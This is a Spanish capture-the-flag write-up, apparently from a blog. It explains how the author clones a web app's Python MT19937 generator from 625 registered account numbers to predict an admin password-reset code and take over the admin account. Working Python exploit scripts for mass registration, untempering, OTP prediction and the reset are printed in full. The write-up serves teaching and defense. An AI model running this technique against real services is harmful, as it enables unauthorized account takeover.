---
layout: challenge
title: "Day 5 · Melchor investigado por defraudar con BitCoins"
date: 2026-12-05
category: web
difficulty: hard
tags: []
---

---


# Análisis del cliente

La aplicación estaba servida mediante Gunicorn (`Content-Type: text/html; charset=utf-8`, `Vary: Cookie`). También había algunas cabeceras extrañas `X-Secur0` y campos `_secur0` en las respuestas, pero los ignoré y seguí investigando el flujo de inicio de sesión.

El cliente `/static/app.js`, de 874 líneas, describía el flujo de autenticación:

```http
POST /api/register    {username, password}
POST /api/login       {username, password}
POST /api/auth/forgot {email}       -> {ok, message, ref?: "AX-XXXXXXXX"}
POST /api/auth/reset  {email, code, new_password}
```

Tres detalles del JavaScript y CSS llamaron mi atención:

1. El comentario de la línea 1 (`// Aurex — cliente del portal: mercados, pestañas de acceso, registro/login y recuperación de admin.`) mencionaba la recuperación del administrador, y esa fue finalmente la vía que utilicé.
2. Un generador LCG decorativo para el código QR:

   ```javascript
   let s = 20261118;
   s = (s*1103515245+12345)&0x7fffffff;
   ```

   Era una distracción, no el generador del OTP.
3. Una regla CSS huérfana `.flagbox / .flagval` → el panel `/admin` (403 para usuarios normales) contenía la flag.

El endpoint de recuperación de contraseña devolvía un `ref` únicamente si el correo electrónico existía (sin distinguir mayúsculas y minúsculas y utilizando `.strip()`).

Un JSON malformado devolvía un 200 genérico; un correo electrónico numérico provocaba un 500 sin traceback, por lo que Flask Debug estaba desactivado.

Un código de recuperación incorrecto devolvía:

```json
{
  "error": "código incorrecto",
  "intentos_restantes": 4
}
```

Había cinco intentos por código. Una vez agotados, tenía que solicitar una nueva recuperación y esperar un periodo de enfriamiento de aproximadamente 10-15 segundos por correo electrónico.

El registro creaba el correo `usuario@correo.com` y devolvía un `account_number` con el formato `AX-` seguido de 8 dígitos hexadecimales.

Con una sesión iniciada, `/api/me` devolvía:

```json
{
  "account_number": "...",
  "is_admin": false,
  "username": "..."
}
```

Por otro lado, `/admin` respondía:

```http
403 Forbidden
```

```text
solo para cuentas con rol de administrador
```

No encontré ningún IDOR ni vulnerabilidad de Mass Assignment que permitiera modificar el rol.

# Primeras hipótesis

Sinceramente, no sabía de dónde procedía aquel código. Estuve barajando varias posibilidades: quizá era el generador QR que acababa de encontrar en el JavaScript, quizá dependía de la hora actual o quizá podía calcularlo a partir del número de cuenta.

En un momento incluso pensé en falsificar la cookie de Flask.

Además, todavía tenía que averiguar qué correo electrónico pertenecía al administrador. Así que fui probando estas ideas una por una y anotando los resultados.

## La cuenta objetivo era admin@aurex.io, no melchor

El oráculo de existencia (presencia o ausencia del campo `ref`) me permitió realizar una enumeración limitada y dirigida de 41 nombres de usuario relacionados con la narrativa, distribuidos entre 21 dominios.

Este fue el resultado positivo:

```http
POST /api/auth/forgot {"email":"admin@aurex.io"}

-> {"ok":true, "message":"...", "ref":"AX-51A94DAD"}
```

No existía ninguna dirección `melchor@...` en la aplicación. El nombre «Melchor» se utilizaba únicamente como parte de la historia del reto para hacer referencia al administrador.

## Los números de cuenta eran salidas consecutivas de MT19937

El campo `account_number` tenía el formato `AX-%08X`, por lo que contenía 32 bits.

Registré 625 cuentas consecutivas (`xwpdmt0000` … `xwpdmt0624`) sin realizar ninguna otra petición entre ellas.

Esto me proporcionó suficientes salidas para clonar el generador y comprobar que podía predecir correctamente el siguiente número de cuenta.

## El ref y el OTP eran las dos salidas siguientes

Justo después del último registro, solicité una recuperación de contraseña para `xwpdmt0624@correo.com`.

La respuesta devolvió:

```json
{
  "ref": "AX-BC2FBCCF"
}
```

Este valor coincidía exactamente con la siguiente salida del generador clonado.

La salida inmediatamente posterior fue:

```python
0xaad37767 = 2865985383
```

Y al calcular:

```python
2865985383 % 1_000_000 = 985383
```

Obtuve el código OTP.

La petición de restablecimiento fue:

```http
POST /api/auth/reset
Content-Type: application/json

{
  "email": "xwpdmt0624@correo.com",
  "code": "985383",
  "new_password": "..."
}
```

Respuesta:

```json
{
  "ok": true,
  "message": "Contraseña actualizada. Ya puedes iniciar sesión."
}
```

La fórmula quedó confirmada:

```python
account_number = getrandbits(32)          # Por cada registro
ref            = getrandbits(32)          # Por cada recuperación (AX-%08X)
otp            = getrandbits(32) % 10^6   # Rellenado con ceros hasta 6 dígitos
```

# Uniendo todas las piezas

Esta es la parte más interesante: recuperar el estado interno del generador mediante *untempering* de las primeras 624 salidas y comprobar que el clon podía predecir correctamente el número 625.

```python
import random, requests

B = 'http://10.10.1.5'
nums = []

for i in range(625):
    result = requests.post(B + '/api/register', json={
        'username': 'xwpdmt%04d' % i,
        'password': 'Pw123456'
    }, timeout=8).json()

    nums.append(int(result['account_number'].split('-')[1], 16))


def un_r(y, s):
    x = y
    for _ in range(32 // s + 1):
        x = y ^ (x >> s)
    return x & 0xffffffff


def un_l(y, s, m):
    x = y
    for _ in range(32 // s + 1):
        x = y ^ ((x << s) & m)
    return x & 0xffffffff


def untemper(y):
    y = un_r(y, 18)
    y = un_l(y, 15, 0xefc60000)
    y = un_l(y, 7, 0x9d2c5680)
    return un_r(y, 11)


state = [untemper(x) for x in nums[:624]]

r = random.Random()
r.setstate((3, tuple(state + [624]), None))

pred = [r.getrandbits(32) for _ in range(300)]

print(
    pred[0],
    hex(nums[624]),
    'match',
    pred[0] == nums[624]
)  # 0x7d8fba52, match True
```

Una vez que la predicción coincidió, utilicé el mismo flujo de números para localizar el `ref` del administrador entre las predicciones.

La siguiente salida del generador sería el código de recuperación:

```python
import requests, time

B = 'http://10.10.1.5'


def forgot(email):
    for _ in range(12):
        data = requests.post(
            B + '/api/auth/forgot',
            json={'email': email},
            timeout=8
        ).json()

        if 'ref' in data:
            return data['ref']

        time.sleep(3)

    raise RuntimeError('rate limit')


probe = forgot('xwpdmt0000@correo.com')

i = pred.index(int(probe.split('-')[1], 16))

admin_ref = forgot('admin@aurex.io')

j = pred.index(int(admin_ref.split('-')[1], 16))

code = '%06d' % (pred[j + 1] % 1000000)  # 951467

requests.post(
    B + '/api/auth/reset',
    json={
        'email': 'admin@aurex.io',
        'code': code,
        'new_password': 'XwpdAdmin2026!'
    },
    timeout=8
)
```

Esto me permitió obtener el código `951467`.

Restablecí la contraseña, inicié sesión como administrador utilizando `XwpdAdmin2026!` y recibí:

```json
{
  "is_admin": true,
  "ok": true
}
```

Finalmente, al realizar `GET /admin`, obtuve:

```html
<code class="flagval">SECUR0{694f86a2f6b828caab3cccbc4f6e3be9}</code>
```

# Las cosas que no funcionaron

Probé varias alternativas antes de encontrar la vulnerabilidad real:

- El LCG utilizado para generar el código QR.
- Semillas basadas en la hora actual.
- Calcular el OTP a partir del número de cuenta.
- Calcular el OTP a partir del `ref`.
- Modificar el rol de usuario.
- Falsificar la cookie de sesión de Flask.

Ninguna de estas opciones funcionó.

Los números de cuenta resultaron ser la pista importante.

# Qué delató al generador

Una vez clonado el estado interno, el mecanismo quedó claro.

El OTP era predecible porque el servidor utilizaba el generador aleatorio de Python (`random`, basado en MT19937) para generar absolutamente todo:

- Números de cuenta.
- Referencias de recuperación (`ref`).
- Códigos OTP.

Con 624 salidas consecutivas de 32 bits es posible reconstruir el estado interno del generador y producir sus siguientes salidas.

El sistema de validación no detectaba el problema porque el desarrollador asumió que «seis dígitos son imposibles de adivinar» y trató un PRNG no criptográfico como si fuera seguro.

Además, exponía 624 salidas del mismo generador a través de un endpoint de registro público.

Esta suposición es incorrecta por varios motivos:

1. **MT19937 no ofrece resistencia criptográfica:** es un generador determinista y predecible.
2. **Su estado interno puede clonarse:** 624 palabras de 32 bits son suficientes para reconstruirlo completamente.
3. **La reducción mediante `% 10^6` no añade entropía:** únicamente reduce el espacio de valores posibles a seis dígitos.

Los números de cuenta parecían identificadores aleatorios, pero en realidad eran salidas del mismo generador que producía los `ref` y los OTP.

Una vez que conseguí suficientes valores, pude predecir las siguientes salidas, incluido el código de recuperación de la cuenta del administrador.

# Flag y validación

**Flag obtenida:**

```text
SECUR0{694f86a2f6b828caab3cccbc4f6e3be9}
```

**Evidencias de explotación:**

1. Restablecimiento de la contraseña de `admin@aurex.io` utilizando el código `951467` → `ok`.
2. Inicio de sesión como administrador → `is_admin: true`.
3. Petición `GET /admin` → respuesta HTTP 200 con la siguiente flag:

```html
<code class="flagval">SECUR0{694f86a2f6b828caab3cccbc4f6e3be9}</code>
```

---

Resolución escrita por [@xwpd](https://xwpd.vercel.app/)